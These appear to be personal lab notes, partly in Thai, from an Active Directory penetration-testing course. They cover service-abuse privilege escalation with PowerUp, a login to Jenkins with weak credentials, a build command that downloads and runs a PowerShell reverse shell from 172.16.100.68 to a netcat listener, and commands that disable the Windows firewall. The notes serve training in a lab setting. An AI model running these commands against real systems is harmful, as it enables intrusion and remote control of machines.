**Exploit a service on dcorp-studentx and elevate privileges to local administrator.** 
```
. .\PowerUp.ps1
Invoke-AllChecks
```
>AbyssWebServer 

```powershell
Invoke-ServiceAbuse -Name 'AbyssWebServer'
```
![[Pasted image 20260823172252.png]]
> john:Password123! as a Local Admin

This is [[Flag 5]]

**Identify a machine in the domain where studentx has local administrative access.**
```powershell
Find-LocalAdminAccess -Verbose
```
>`dcorp-ci`
>`dcorp-adminsrv`
>`dcorp-appsrv`
>`dcorp-mgmt`

**Using privileges of a user on Jenkins on 172.16.3.11:8080, get admin privileges on 172.16.3.11 - the dcorp-ci server**
```HTTP
172.16.3.11:8080
```
![[Pasted image 20260823173421.png]]

Try to login builduser:builduser and It's work
![[Pasted image 20260823173532.png]]

สั่งให้รันคำสั่งไปโหลดไฟล์แล้วรัน  (revshell)
```powershell
powershell.exe iex (iwr http://172.16.100.68/Invoke-PowerShellTcp.ps1 -UseBasicParsing);Power -Reverse -IPAddress 172.16.100.68 -Port 443
```
![[Pasted image 20260823174022.png]]

เปิด listening รอ revshell
```powershell 
.\nc.exe -lvnp 443
```
![[Pasted image 20260823173834.png]]

เปิด Web server เพื่อให้ jenkins มาดึงไฟล์ ใช้ hfs.exe
```powershell
.\hfs.exe
```
![[Pasted image 20260823174302.png]]

ปิด Firewall ด้วย Local Admin ที่ได้มา (่john)
```powershell
netsh advfirewall set allprofiles state off #สั่งปืด

netsh advfirewall show allprofiles state #ดูว่าปิดจริงมั้ย
```
![[Pasted image 20260823180020.png]]

สั่ง Build แล้วเข้าไปดู output
![[Pasted image 20260823174446.png]]

ได้ Shell
![[Pasted image 20260823181652.png]]

[[Flag 8]]

![[Pasted image 20260823181747.png]]